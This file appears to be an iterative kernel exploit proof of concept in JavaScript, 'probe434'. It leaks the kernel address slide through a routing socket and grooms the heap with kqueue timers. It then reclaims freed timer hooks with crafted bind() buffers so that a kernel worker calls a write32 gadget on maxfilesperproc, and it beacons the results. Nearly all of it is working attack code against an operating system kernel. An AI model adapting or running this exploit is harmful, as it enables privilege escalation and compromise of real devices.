// probe434 — EVFILT hook reclaim WITH a quarantine flush, then bind payload.
//
// Corrections that make this the strongest attempt so far:
//  - malloc_type_init 0x80e31a30 writes byte [ks_handle+8]=0 and nothing else
//    does, so the malloc zone is SIZE-CLASS ONLY. Type segregation was a
//    misreading; bind(120) and the kqueue hook share zone 128.
//  - probe430's 30 binds missed because closeA's last-freed (hottest) hooks sit
//    in the 125-deep quarantine residue; malloc pops the STOCK, not the
//    quarantine. probe433's 8 AIO arrays had the same problem.
//
// Fix: after closeA, immediately close a second kqueue kqF armed with exactly
// 125 timers. Those 125 frees fill the residue and force a dump containing the
// hot tail into the stock; the dump is the newest, so the 30 bind(120) calls
// that follow pop it. Bind bytes at the hook offsets:
//   +0x50 = 1                  ta_pending (esi)
//   +0x58 = 0x80472868+slide   ta_func (CFI-valid write32)
//   +0x60 = maxfilesperproc+slide  ta_context (rdi)
// If a hot hook is reclaimed while its expiry task is still queued, the worker
// calls write32(maxfilesperproc, 1); poll(pfds,0x401,0) then returns -1/EINVAL.
//
// Rounds: 0 kqueues/sockets | 1 RTM leak | 2 calibrate + baseline |
//         3 armF+armA+closeA+closeF+30 binds | 4 wait+poll | 5 late poll
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, bind: 104, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 900, F = 125, N_BIND = 30;
const BASE_NS = 100000, CAL_NS = 200000;
const P434_SCG = 0xffffffff83b5c310n, P434_RET180 = 0xffffffff80d08650n;
const P434_THUNK0 = 0xffffffff80472868n, P434_MAXF0 = 0xffffffff83b60428n;
let ch = 0, chF = 0, tsArr = 0, tsFLong = 0, sa = 0;
let opt = 0, rtmts = 0, sleep100 = 0, pfds = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, kqF = -1, rtmFd = -1, bsock = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P434_SLIDE = 0x5e220000n, rtmRecv = -2;
let armF = -2, armA = -2, clsA = -2, clsF = -2;
let basePoll = -2, baseErr = -1, postPoll = -2, postErr = -1, latePoll = -2, lateErr = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildFakeSa() {
  const thunk = P434_THUNK0 + P434_SLIDE;
  const target = P434_MAXF0 + P434_SLIDE;
  for (let i = 0; i < 120; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write16(sa + 0x50, 1);
  write64(sa + 0x58, thunk);
  write64(sa + 0x60, target);
}
function buildPfds() {
  for (let i = 0; i < 0x401; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chF = malloc(F * 0x20);
  tsFLong = malloc(16);
  sa = malloc(120);
  opt = malloc(16); rtmts = malloc(16); sleep100 = malloc(16); pfds = malloc(0x401 * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  setTs(tsFLong, 99, 0n);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqF' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillCalib(); buildPfds();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst(); fillkev(chF, F, 0x9000, tsFLong); buildFakeSa();
    const c = [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqF, chF, F, 0, 0, 0], tag: 'armF' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqF], tag: 'closeF' }];
    for (let i = 0; i < N_BIND; i++) c.push({ rax: SYS.bind, address: t.syscall_wrapper, args: [bsock, sa, 120], tag: 'bind' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R === 4) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'wait' },
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'postPoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'latePoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqF = num(v[3]); rtmFd = num(v[4]); bsock = num(v[5]);
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[4]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P434_SCG, s2 = b - P434_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P434_SLIDE = s1; leakOk = 1; }
      beacon('P434L', `recv=${rtmRecv}|slide=0x${P434_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P434L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    calArm = num(v[2]); calCls = num(v[4]); basePoll = num(v[5]); baseErr = errnoAt(v[6]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1 = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1 - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    beacon('P434CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns|base=${basePoll}/${baseErr}`);
    return false;
  }
  if (R === 3) {
    armF = num(v[1]); armA = num(v[2]); clsA = num(v[3]); clsF = num(v[4]);
    beacon('P434H', `armF=${armF}|armA=${armA}|closeA=${clsA}|closeF=${clsF}|binds=${N_BIND}|F=${F}|leak=${leakOk}|slide=0x${P434_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 4) { postPoll = num(v[2]); postErr = errnoAt(v[3]); }
  else { latePoll = num(v[1]); lateErr = errnoAt(v[2]); }
  beacon('P434P' + R, `ret=${R === 4 ? postPoll : latePoll}|err=${R === 4 ? postErr : lateErr}`);
  return false;
}
function poc_finish() {
  beacon('P434', `leak=${leakOk}|slide=0x${P434_SLIDE.toString(16)}|a=${aNs.toFixed(1)}|armF=${armF}|armA=${armA},${clsA},${clsF}|base=${basePoll}/${baseErr}|post=${postPoll}/${postErr}|late=${latePoll}/${lateErr}`);
}
